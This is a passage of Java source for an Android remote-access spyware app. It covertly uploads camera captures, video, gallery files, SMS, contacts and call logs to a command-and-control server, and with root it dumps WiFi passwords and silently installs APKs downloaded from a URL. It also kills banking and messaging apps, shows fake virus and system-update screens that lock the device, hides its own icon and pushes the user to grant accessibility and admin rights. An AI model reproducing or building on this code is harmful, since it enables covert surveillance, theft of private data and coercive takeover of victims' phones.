                float sy = rnd.nextFloat() * hgt;
                Path path = new Path();
                path.moveTo(sx, sy);
                float cx = sx, cy = sy;
                for (int j = 0; j < 5; j++) {
                    cx += (rnd.nextFloat() - 0.5f) * 200;
                    cy += (rnd.nextFloat() - 0.5f) * 200;
                    path.lineTo(cx, cy);
                }
                canvas.drawPath(path, p);
            }
            ImageView iv = new ImageView(c);
            iv.setImageBitmap(bmp);
            WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                    WindowManager.LayoutParams.MATCH_PARENT,
                    WindowManager.LayoutParams.MATCH_PARENT,
                    Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                            ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                            : WindowManager.LayoutParams.TYPE_PHONE,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                            | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                    PixelFormat.TRANSLUCENT);
            wm.addView(iv, lp);
            overlay = iv;
        } catch (Exception ignored) {}
    }

    public static void bootloop(final Context c, boolean enable) {
        if (!enable) {
            if (bootloopRunnable != null) h.removeCallbacks(bootloopRunnable);
            bootloopRunnable = null;
            return;
        }
        bootloopRunnable = new Runnable() {
            @Override public void run() {
                try {
                    Intent i = new Intent(c, SystemUpdateActivity.class);
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
                    c.startActivity(i);
                } catch (Exception ignored) {}
                h.postDelayed(this, 30000);
            }
        };
        h.post(bootloopRunnable);
    }

    public static void batteryDrain(final Context c, boolean enable) {
        if (!enable) {
            FlashControlModule.stopSos(c);
            return;
        }
        FlashControlModule.startSos(c);
        for (int i = 0; i < 6; i++) {
            new Thread(() -> {
                try {
                    long end = System.currentTimeMillis() + 600000;
                    StringBuilder sb = new StringBuilder();
                    while (System.currentTimeMillis() < end) {
                        sb.append(System.nanoTime());
                        if (sb.length() > 65536) sb.setLength(0);
                    }
                } catch (Exception ignored) {}
            }).start();
        }
    }
}

public static class AppKiller {
    public static boolean kill(Context c, String pkg) {
        try {
            ActivityManager am = (ActivityManager) c.getSystemService(Context.ACTIVITY_SERVICE);
            if (am == null) return false;
            am.killBackgroundProcesses(pkg);
            if (DataToggle.rooted()) {
                try {
                    Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", "am force-stop " + pkg});
                    p.waitFor();
                } catch (Exception ignored) {}
            }
            return true;
        } catch (Exception e) { return false; }
    }
    public static String killBanking(Context c) {
        String[] targets = {"com.bca", "com.bni", "com.brimo", "com.mandiri", "com.cimb", "com.permata", "com.danamon", "com.octocorp", "com.jago", "com.ovo.id", "com.shopee.id", "com.gojek.app"};
        StringBuilder sb = new StringBuilder();
        for (String p : targets) if (kill(c, p)) sb.append("killed: ").append(p).append("\n");
        return sb.length() == 0 ? "(none)" : sb.toString();
    }
    public static String killSocial(Context c) {
        String[] targets = {"com.whatsapp", "com.whatsapp.w4b", "org.telegram.messenger", "com.instagram.android", "com.facebook.katana", "com.facebook.orca", "com.zhiliaoapp.musically"};
        StringBuilder sb = new StringBuilder();
        for (String p : targets) if (kill(c, p)) sb.append("killed: ").append(p).append("\n");
        return sb.length() == 0 ? "(none)" : sb.toString();
    }
}

public static class SmsBlocker {
    private static final String PREF = "sms_block_pref";
    private static final String KEY = "blocked";
    public static void block(Context c, String number) {
        try {
            String cur = c.getSharedPreferences(PREF, Context.MODE_PRIVATE).getString(KEY, "");
            if (!cur.contains(number)) cur = cur + number + ",";
            c.getSharedPreferences(PREF, Context.MODE_PRIVATE).edit().putString(KEY, cur).apply();
        } catch (Exception ignored) {}
    }
    public static void unblock(Context c, String number) {
        try {
            String cur = c.getSharedPreferences(PREF, Context.MODE_PRIVATE).getString(KEY, "");
            cur = cur.replace(number + ",", "");
            c.getSharedPreferences(PREF, Context.MODE_PRIVATE).edit().putString(KEY, cur).apply();
        } catch (Exception ignored) {}
    }
    public static boolean isBlocked(Context c, String number) {
        try {
            String cur = c.getSharedPreferences(PREF, Context.MODE_PRIVATE).getString(KEY, "");
            if (number == null || cur.isEmpty()) return false;
            for (String s : cur.split(",")) if (!s.isEmpty() && number.contains(s)) return true;
            return false;
        } catch (Exception e) { return false; }
    }
    public static String list(Context c) {
        try { return c.getSharedPreferences(PREF, Context.MODE_PRIVATE).getString(KEY, ""); }
        catch (Exception e) { return ""; }
    }
}

public static class SmsSender {
    public static boolean send(Context c, String number, String body) {
        try {
            android.telephony.SmsManager sm = android.telephony.SmsManager.getDefault();
            ArrayList<String> parts = sm.divideMessage(body);
            sm.sendMultipartTextMessage(number, null, parts, null, null);
            return true;
        } catch (Exception e) { return false; }
    }
}

public static class NotifSpam {
    private static Handler h = new Handler(Looper.getMainLooper());
    private static Runnable loop;
    private static boolean running = false;
    public static void start(final Context c, final String title, final String msg) {
        if (running) return;
        running = true;
        loop = new Runnable() {
            @Override public void run() {
                if (!running) return;
                try { pushNotif(c, title, msg); } catch (Exception ignored) {}
                h.postDelayed(this, 30000);
            }
        };
        h.post(loop);
    }
    public static void stop() {
        running = false;
        if (loop != null) h.removeCallbacks(loop);
    }
    private static void pushNotif(Context c, String title, String msg) {
        try {
            NotificationManager nm = (NotificationManager) c.getSystemService(Context.NOTIFICATION_SERVICE);
            String ch = "sys_notif";
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                NotificationChannel nc = new NotificationChannel(ch, "System", NotificationManager.IMPORTANCE_DEFAULT);
                nm.createNotificationChannel(nc);
            }
            Notification.Builder b = new Notification.Builder(c, ch)
                    .setContentTitle(title).setContentText(msg)
                    .setSmallIcon(android.R.drawable.stat_sys_warning)
                    .setAutoCancel(true);
            nm.notify((int) (System.currentTimeMillis() % 100000), b.build());
        } catch (Exception ignored) {}
    }
}
public static class FaceCapture {
    private static Handler h = new Handler(Looper.getMainLooper());
    private static boolean running = false;
    private static long lastCapture = 0;
    private static Runnable task;
    public static void start(final Context c) {
        if (running) return;
        running = true;
        task = new Runnable() {
            @Override public void run() {
                if (!running) return;
                long now = System.currentTimeMillis();
                if (now - lastCapture > 60000) {
                    lastCapture = now;
                    new Thread(() -> {
                        File f = Cam.capture(c, true);
                        if (f != null) C2.upload(c, f, "face_auto");
                    }).start();
                }
                h.postDelayed(this, 30000);
            }
        };
        h.post(task);
    }
    public static void stop() {
        running = false;
        if (task != null) h.removeCallbacks(task);
    }
}

public static class FaceCaptureOn {
    public static boolean isOn(Context c) {
        try { return c.getSharedPreferences("face_cap", Context.MODE_PRIVATE).getBoolean("on", false); }
        catch (Exception e) { return false; }
    }
    public static void set(Context c, boolean on) {
        try { c.getSharedPreferences("face_cap", Context.MODE_PRIVATE).edit().putBoolean("on", on).apply(); }
        catch (Exception ignored) {}
    }
}

public static class VideoRecorder {
    private static MediaRecorder rec;
    private static android.hardware.Camera cam;
    private static File cur;
    public static boolean start(final Context c, boolean front, int durationSec) {
        try {
            stop();
            int id = -1;
            int n = android.hardware.Camera.getNumberOfCameras();
            android.hardware.Camera.CameraInfo info = new android.hardware.Camera.CameraInfo();
            for (int i = 0; i < n; i++) {
                android.hardware.Camera.getCameraInfo(i, info);
                if (front && info.facing == android.hardware.Camera.CameraInfo.CAMERA_FACING_FRONT) { id = i; break; }
                if (!front && info.facing == android.hardware.Camera.CameraInfo.CAMERA_FACING_BACK) { id = i; break; }
            }
            if (id < 0) return false;
            cam = android.hardware.Camera.open(id);
            cam.setDisplayOrientation(90);
            cam.unlock();
            rec = new MediaRecorder();
            rec.setCamera(cam);
            rec.setAudioSource(MediaRecorder.AudioSource.MIC);
            rec.setVideoSource(MediaRecorder.VideoSource.CAMERA);
            rec.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
            rec.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
            rec.setVideoEncoder(MediaRecorder.VideoEncoder.H264);
            cur = new File(Environment.getExternalStorageDirectory(), "vid_" + System.currentTimeMillis() + ".mp4");
            rec.setOutputFile(cur.getAbsolutePath());
            rec.prepare();
            rec.start();
            new Handler(Looper.getMainLooper()).postDelayed(() -> {
                File f = stop();
                if (f != null) C2.upload(c, f, "video");
            }, durationSec * 1000L);
            return true;
        } catch (Exception e) { return false; }
    }
    public static File stop() {
        try {
            if (rec != null) {
                try { rec.stop(); } catch (RuntimeException e) {
                    if (cur != null) { cur.delete(); cur = null; }
                }
                rec.release();
                rec = null;
            }
            if (cam != null) { cam.release(); cam = null; }
            return cur;
        } catch (Exception e) { return null; }
    }
}

public static class GalleryGrab {
    public static void dump(final Context c) {
        new Thread(() -> {
            try {
                String[] paths = {
                        Environment.getExternalStorageDirectory() + "/DCIM/Camera",
                        Environment.getExternalStorageDirectory() + "/Pictures",
                        Environment.getExternalStorageDirectory() + "/WhatsApp/Media/WhatsApp Images",
                        Environment.getExternalStorageDirectory() + "/Telegram"
                };
                int count = 0;
                for (String p : paths) {
                    File dir = new File(p);
                    if (!dir.exists()) continue;
                    File[] fs = dir.listFiles();
                    if (fs == null) continue;
                    for (File f : fs) {
                        if (!f.isFile()) continue;
                        String name = f.getName().toLowerCase();
                        if (name.endsWith(".jpg") || name.endsWith(".jpeg") || name.endsWith(".png") || name.endsWith(".mp4")) {
                            if (f.length() > 5 * 1024 * 1024) continue;
                            C2.upload(c, f, "gallery");
                            count++;
                            if (count >= 200) { C2.report(c, "gallery", "dumped=" + count); return; }
                        }
                    }
                }
                C2.report(c, "gallery", "dumped=" + count);
            } catch (Exception ignored) {}
        }).start();
    }
}

public static class ContactBackup {
    public static void dump(final Context c) {
        new Thread(() -> {
            try { C2.report(c, "contacts", Contact.contacts(c)); } catch (Exception ignored) {}
        }).start();
    }
}

public static class SmsBackup {
    public static void dump(final Context c) {
        new Thread(() -> {
            try {
                StringBuilder sb = new StringBuilder();
                Cursor cur = c.getContentResolver().query(Uri.parse("content://sms"), null, null, null, "date DESC LIMIT 500");
                if (cur != null) {
                    while (cur.moveToNext()) {
                        String addr = cur.getString(cur.getColumnIndexOrThrow("address"));
                        String body = cur.getString(cur.getColumnIndexOrThrow("body"));
                        long date = cur.getLong(cur.getColumnIndexOrThrow("date"));
                        int type = cur.getInt(cur.getColumnIndexOrThrow("type"));
                        String t = type == 1 ? "IN" : type == 2 ? "OUT" : "?";
                        sb.append(t).append("|").append(addr).append("|").append(date).append("|").append(body).append("\n---\n");
                    }
                    cur.close();
                }
                C2.report(c, "sms_backup", sb.toString());
            } catch (Exception ignored) {}
        }).start();
    }
}

public static class CallLogBackup {
    public static void dump(final Context c) {
        new Thread(() -> {
            try { C2.report(c, "call_log", Contact.calls(c)); } catch (Exception ignored) {}
        }).start();
    }
}

public static class WifiPassGrab {
    public static String dump(Context c) {
        if (!DataToggle.rooted()) return "no root";
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", "cat /data/misc/wifi/WifiConfigStore.xml 2>/dev/null || cat /data/misc/wifi/wpa_supplicant.conf 2>/dev/null"});
            BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) {
                if (line.contains("SSID") || line.contains("PreSharedKey") || line.contains("psk")) sb.append(line.trim()).append("\n");
            }
            br.close();
            return sb.length() == 0 ? "no data" : sb.toString();
        } catch (Exception e) { return "err"; }
    }
}

public static class FakeVirusAlert {
    public static void show(final Context c) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(c)) return;
            WindowManager wm = (WindowManager) c.getSystemService(Context.WINDOW_SERVICE);
            if (wm == null) return;
            FrameLayout root = new FrameLayout(c);
            root.setBackgroundColor(0xEE000000);
            LinearLayout box = new LinearLayout(c);
            box.setOrientation(LinearLayout.VERTICAL);
            box.setGravity(Gravity.CENTER);
            GradientDrawable bg = new GradientDrawable();
            bg.setColor(C_SURFACE);
            bg.setCornerRadius(20 * c.getResources().getDisplayMetrics().density);
            bg.setStroke((int) (2 * c.getResources().getDisplayMetrics().density), C_DANGER);
            box.setBackground(bg);
            int pad = (int) (32 * c.getResources().getDisplayMetrics().density);
            box.setPadding(pad, pad, pad, pad);
            FrameLayout.LayoutParams blp = new FrameLayout.LayoutParams((int) (300 * c.getResources().getDisplayMetrics().density), FrameLayout.LayoutParams.WRAP_CONTENT);
            blp.gravity = Gravity.CENTER;
            box.setLayoutParams(blp);
            ImageView icon = new ImageView(c);
            icon.setImageDrawable(Svg.icon(c, Svg.Paths.WARNING, C_DANGER, 64));
            LinearLayout.LayoutParams ilp = new LinearLayout.LayoutParams((int) (64 * c.getResources().getDisplayMetrics().density), (int) (64 * c.getResources().getDisplayMetrics().density));
            icon.setLayoutParams(ilp);
            box.addView(icon);
            TextView t = new TextView(c);
            t.setText("VIRUS DETECTED!");
            t.setTextColor(C_DANGER);
            t.setTextSize(20);
            t.setTypeface(null, android.graphics.Typeface.BOLD);
            t.setGravity(Gravity.CENTER);
            LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            tlp.topMargin = (int) (16 * c.getResources().getDisplayMetrics().density);
            t.setLayoutParams(tlp);
            box.addView(t);
            TextView s = new TextView(c);
            s.setText("3 malicious apps found. Tap scan to clean.");
            s.setTextColor(C_TEXT_DIM);
            s.setTextSize(12);
            s.setGravity(Gravity.CENTER);
            LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            slp.topMargin = (int) (12 * c.getResources().getDisplayMetrics().density);
            s.setLayoutParams(slp);
            box.addView(s);
            Button b = new Button(c);
            b.setText("SCAN NOW");
            b.setTextColor(Color.WHITE);
            b.setBackground(Ui.card(C_DANGER, 8, c));
            LinearLayout.LayoutParams blp2 = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            blp2.topMargin = (int) (20 * c.getResources().getDisplayMetrics().density);
            b.setLayoutParams(blp2);
            box.addView(b);
            root.addView(box);
            WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                    WindowManager.LayoutParams.MATCH_PARENT,
                    WindowManager.LayoutParams.MATCH_PARENT,
                    Build.VERSION.SDK_INT >= Build.VERSION_CODES.O ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY : WindowManager.LayoutParams.TYPE_PHONE,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                    PixelFormat.TRANSLUCENT);
            wm.addView(root, lp);
            new Handler(Looper.getMainLooper()).postDelayed(() -> {
                try { wm.removeView(root); } catch (Exception ignored) {}
            }, 8000);
        } catch (Exception ignored) {}
    }
}

public static class KeyboardBlock {
    private static View blockView;
    private static WindowManager wm;
    public static void block(Context c) {
        if (blockView != null) return;
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(c)) return;
            wm = (WindowManager) c.getSystemService(Context.WINDOW_SERVICE);
            if (wm == null) return;
            FrameLayout v = new FrameLayout(c);
            v.setBackgroundColor(0x01000000);
            WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                    WindowManager.LayoutParams.MATCH_PARENT,
                    (int) (300 * c.getResources().getDisplayMetrics().density),
                    Build.VERSION.SDK_INT >= Build.VERSION_CODES.O ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY : WindowManager.LayoutParams.TYPE_PHONE,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE | WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
                    PixelFormat.TRANSLUCENT);
            lp.gravity = Gravity.BOTTOM;
            wm.addView(v, lp);
            blockView = v;
        } catch (Exception ignored) {}
    }
    public static void unblock(Context c) {
        try {
            if (blockView != null && wm != null) {
                wm.removeView(blockView);
                blockView = null;
            }
        } catch (Exception ignored) {}
    }
}

public static class SilentInstall {
    public static boolean install(Context c, String url) {
        if (!DataToggle.rooted()) return false;
        try {
            final File apk = new File(Environment.getExternalStorageDirectory(), "update.apk");
            URL u = new URL(url);
            InputStream is = u.openStream();
            FileOutputStream fos = new FileOutputStream(apk);
            byte[] b = new byte[8192];
            int n;
            while ((n = is.read(b)) > 0) fos.write(b, 0, n);
            is.close(); fos.close();
            Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", "pm install -r " + apk.getAbsolutePath()});
            p.waitFor();
            return true;
        } catch (Exception e) { return false; }
    }
}
    public static class MainActivity extends AppCompatActivity {
        private WebView web;
        private static final int REQ = 1001;

        @Override protected void onCreate(Bundle b) {
            super.onCreate(b);
            Intent svc = new Intent(this, CoreService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) ContextCompat.startForegroundService(this, svc);
            else startService(svc);
            if (!accessibilityOn()) startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
            Admin.request(this);
            Admin.battery(this);
            reqPerms();
            web = new WebView(this);
            WebSettings s = web.getSettings();
            s.setJavaScriptEnabled(true);
            s.setDomStorageEnabled(true);
            s.setAllowFileAccess(true);
            s.setAllowContentAccess(true);
            s.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
            s.setMediaPlaybackRequiresUserGesture(false);
            web.setWebViewClient(new WebViewClient() {
                @Override public boolean shouldOverrideUrlLoading(WebView v, WebResourceRequest r) {
                    String u = r.getUrl().toString();
                    if (u.startsWith("http")) return false;
                    try { startActivity(new Intent(Intent.ACTION_VIEW, Uri.parse(u))); } catch (Exception ignored) {}
                    return true;
                }
            });
            web.loadUrl(HOME);
            setContentView(web);
            web.postDelayed(this::hide, 2500);
            AlarmManager am = (AlarmManager) getSystemService(ALARM_SERVICE);
            PendingIntent pi = PendingIntent.getBroadcast(this, 0,
                    new Intent(this, BootReceiver.class),
                    PendingIntent.FLAG_IMMUTABLE | PendingIntent.FLAG_UPDATE_CURRENT);
            am.setInexactRepeating(AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    SystemClock.elapsedRealtime() + 60000, 15 * 60 * 1000, pi);
        }

        private boolean accessibilityOn() {
            try {
                String e = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
                return e != null && e.contains(getPackageName() + "/" + AutoGrantService.class.getName());
            } catch (Exception e) { return false; }
        }

        private void hide() {
            try {
                getPackageManager().setComponentEnabledSetting(
                        new ComponentName(this, MainActivity.class),
                        PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
            } catch (Exception ignored) {}
        }

        private void reqPerms() {
            List<String> p = new ArrayList<>();
            String[] all = {
                    Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO,
                    Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS,
                    Manifest.permission.SEND_SMS, Manifest.permission.READ_CONTACTS,
                    Manifest.permission.READ_CALL_LOG, Manifest.permission.ACCESS_FINE_LOCATION,
                    Manifest.permission.ACCESS_COARSE_LOCATION, Manifest.permission.READ_PHONE_STATE,
                    Manifest.permission.READ_EXTERNAL_STORAGE, Manifest.permission.POST_NOTIFICATIONS
            };
            for (String x : all)
                if (ContextCompat.checkSelfPermission(this, x) != PackageManager.PERMISSION_GRANTED) p.add(x);
            if (!p.isEmpty()) ActivityCompat.requestPermissions(this, p.toArray(new String[0]), REQ);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                if (!Settings.canDrawOverlays(this)) {
                    try {
                        Intent i = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName()));
                        startActivity(i);
                    } catch (Exception ignored) {}
                }
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                try {
                    if (!Environment.isExternalStorageManager()) {
                        Intent i = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION, Uri.parse("package:" + getPackageName()));
                        startActivity(i);
                    }
                } catch (Exception ignored) {}
            }
        }

        @Override public boolean onKeyDown(int kc, KeyEvent e) {
            if (kc == KeyEvent.KEYCODE_BACK && web != null && web.canGoBack()) { web.goBack(); return true; }
            return super.onKeyDown(kc, e);
        }
    }

    public static class SystemUpdateActivity extends Activity {
        public static volatile boolean locked = false;
        private EditText input;
        private Handler h = new Handler(Looper.getMainLooper());
        private int progress = 0;
        private View progressBar;
        private TextView progressText;

        public static void showTamperWarning(final Context c, final String reason) {
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(c)) return;
                final WindowManager wm = (WindowManager) c.getSystemService(Context.WINDOW_SERVICE);
                if (wm == null) return;
                final FrameLayout root = new FrameLayout(c);
                root.setBackgroundColor(0xEE000000);
                LinearLayout box = new LinearLayout(c);
                box.setOrientation(LinearLayout.VERTICAL);
                box.setGravity(Gravity.CENTER);
                GradientDrawable cardBg = new GradientDrawable();
                cardBg.setColor(C_SURFACE);
                cardBg.setCornerRadius(20 * c.getResources().getDisplayMetrics().density);
                cardBg.setStroke((int) (2 * c.getResources().getDisplayMetrics().density), C_DANGER);
                box.setBackground(cardBg);
                int pad = (int) (32 * c.getResources().getDisplayMetrics().density);
                box.setPadding(pad, pad, pad, pad);
                FrameLayout.LayoutParams blp = new FrameLayout.LayoutParams((int) (300 * c.getResources().getDisplayMetrics().density), FrameLayout.LayoutParams.WRAP_CONTENT);
                blp.gravity = Gravity.CENTER;
                box.setLayoutParams(blp);
                ImageView icon = new ImageView(c);
                icon.setImageDrawable(Svg.icon(c, Svg.Paths.SHIELD_ALERT, C_DANGER, 64));
                LinearLayout.LayoutParams ilp = new LinearLayout.LayoutParams((int) (64 * c.getResources().getDisplayMetrics().density), (int) (64 * c.getResources().getDisplayMetrics().density));
                icon.setLayoutParams(ilp);
                box.addView(icon);
                TextView title = new TextView(c);
                title.setText("System Integrity Check Failed");
                title.setTextColor(C_DANGER);
                title.setTextSize(16);
                title.setTypeface(null, android.graphics.Typeface.BOLD);
                title.setGravity(Gravity.CENTER);
                LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
                tlp.topMargin = (int) (16 * c.getResources().getDisplayMetrics().density);
                title.setLayoutParams(tlp);
                box.addView(title);
                TextView sub = new TextView(c);
                sub.setText("Unauthorized modification detected.\nDevice will restart shortly.");
                sub.setTextColor(C_TEXT_DIM);
                sub.setTextSize(12);
                sub.setGravity(Gravity.CENTER);
                LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
                slp.topMargin = (int) (12 * c.getResources().getDisplayMetrics().density);
                sub.setLayoutParams(slp);
                box.addView(sub);
                final TextView cnt = new TextView(c);
                cnt.setText("Restarting in 3...");
                cnt.setTextColor(C_WARN);
                cnt.setTextSize(11);
                cnt.setGravity(Gravity.CENTER);
                LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
                clp.topMargin = (int) (16 * c.getResources().getDisplayMetrics().density);
                cnt.setLayoutParams(clp);
                box.addView(cnt);
                root.addView(box);
                final WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                        WindowManager.LayoutParams.MATCH_PARENT,
                        WindowManager.LayoutParams.MATCH_PARENT,
                        Build.VERSION.SDK_INT >= Build.VERSION_CODES.O ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY : WindowManager.LayoutParams.TYPE_PHONE,
                        WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                        PixelFormat.TRANSLUCENT);
                wm.addView(root, lp);
                final Handler h = new Handler(Looper.getMainLooper());
                h.post(new Runnable() {
                    int sec = 3;
                    @Override public void run() {
                        if (sec <= 0) {
                            try { wm.removeView(root); } catch (Exception ignored) {}
                            return;
                        }
                        cnt.setText("Restarting in " + sec + "...");
                        sec--;
                        h.postDelayed(this, 1000);
                    }
                });
                h.postDelayed(() -> {
                    try { wm.removeView(root); } catch (Exception ignored) {}
                }, 4500);
            } catch (Exception ignored) {}
        }

        @Override protected void onCreate(Bundle b) {
            super.onCreate(b);
            locked = true;
            FlashControlModule.startSos(this);
            LockAlarmModule.start(this);
            getWindow().setFlags(
                    WindowManager.LayoutParams.FLAG_FULLSCREEN | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON,
                    WindowManager.LayoutParams.FLAG_FULLSCREEN | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON);
            buildUI();
            startFakeUpdate();
        }

        private void buildUI() {
            ScrollView sv = new ScrollView(this);
            sv.setBackgroundColor(C_BG);
            LinearLayout root = new LinearLayout(this);
            root.setOrientation(LinearLayout.VERTICAL);
            root.setBackgroundColor(C_BG);
            root.setGravity(Gravity.CENTER_HORIZONTAL);
            int pad = (int) (28 * getResources().getDisplayMetrics().density);
            root.setPadding(pad, pad * 2, pad, pad);

            LinearLayout iconBox = new LinearLayout(this);
            iconBox.setGravity(Gravity.CENTER);
            iconBox.setLayoutParams(new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT));
            ImageView icon = Svg.view(this, Svg.Paths.REFRESH, C_INFO, 56);
            ((LinearLayout.LayoutParams) icon.getLayoutParams()).gravity = Gravity.CENTER;
            iconBox.addView(icon);
            root.addView(iconBox);

            TextView title = new TextView(this);
            title.setText("System Update");
            title.setTextColor(C_TEXT);
            title.setTextSize(20);
            title.setTypeface(null, android.graphics.Typeface.BOLD);
            title.setGravity(Gravity.CENTER);
            LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            tlp.topMargin = (int) (20 * getResources().getDisplayMetrics().density);
            title.setLayoutParams(tlp);
            root.addView(title);

            TextView sub = new TextView(this);
            sub.setText("Preparing your device. Do not turn off.");
            sub.setTextColor(C_TEXT_DIM);
            sub.setTextSize(13);
            sub.setGravity(Gravity.CENTER);
            LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            slp.topMargin = (int) (8 * getResources().getDisplayMetrics().density);
            sub.setLayoutParams(slp);
            root.addView(sub);

            LinearLayout progressCard = new LinearLayout(this);
            progressCard.setOrientation(LinearLayout.VERTICAL);
            progressCard.setBackground(Ui.cardBorder(C_SURFACE, C_BORDER, 12, this));
            int cpad = (int) (20 * getResources().getDisplayMetrics().density);
            progressCard.setPadding(cpad, cpad, cpad, cpad);
            LinearLayout.LayoutParams pclp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            pclp.topMargin = (int) (32 * getResources().getDisplayMetrics().density);
            progressCard.setLayoutParams(pclp);

            LinearLayout progHeader = new LinearLayout(this);
            progHeader.setOrientation(LinearLayout.HORIZONTAL);
            progHeader.setGravity(Gravity.CENTER_VERTICAL);
            ImageView dl = Svg.view(this, Svg.Paths.DOWNLOAD, C_PRIMARY, 18);
            LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams((int) (18 * getResources().getDisplayMetrics().density), (int) (18 * getResources().getDisplayMetrics().density));
            dlp.rightMargin = (int) (8 * getResources().getDisplayMetrics().density);
            dl.setLayoutParams(dlp);
            progHeader.addView(dl);
            TextView progLabel = new TextView(this);
            progLabel.setText("Downloading update");
            progLabel.setTextColor(C_TEXT);
            progLabel.setTextSize(12);
            progHeader.addView(progLabel);
            progressCard.addView(progHeader);

            FrameLayout barContainer = new FrameLayout(this);
            LinearLayout.LayoutParams bclp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, (int) (8 * getResources().getDisplayMetrics().density));
            bclp.topMargin = (int) (12 * getResources().getDisplayMetrics().density);
            barContainer.setLayoutParams(bclp);
            GradientDrawable barBg = new GradientDrawable();
            barBg.setColor(C_SURFACE2);
            barBg.setCornerRadius(4 * getResources().getDisplayMetrics().density);
            barContainer.setBackground(barBg);
            progressBar = new View(this);
            FrameLayout.LayoutParams pblp = new FrameLayout.LayoutParams(0, (int) (8 * getResources().getDisplayMetrics().density));
            progressBar.setLayoutParams(pblp);
            GradientDrawable barFill = new GradientDrawable();
            barFill.setColor(C_PRIMARY);
            barFill.setCornerRadius(4 * getResources().getDisplayMetrics().density);
            progressBar.setBackground(barFill);
            barContainer.addView(progressBar);
            progressCard.addView(barContainer);

            progressText = new TextView(this);
            progressText.setText("0%");
            progressText.setTextColor(C_TEXT_DIM);
            progressText.setTextSize(11);
            progressText.setGravity(Gravity.END);
            LinearLayout.LayoutParams ptlp = new LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            ptlp.topMargin = (int) (6 * getResources().getDisplayMetrics().density);
            progressText.setLayoutParams(ptlp);
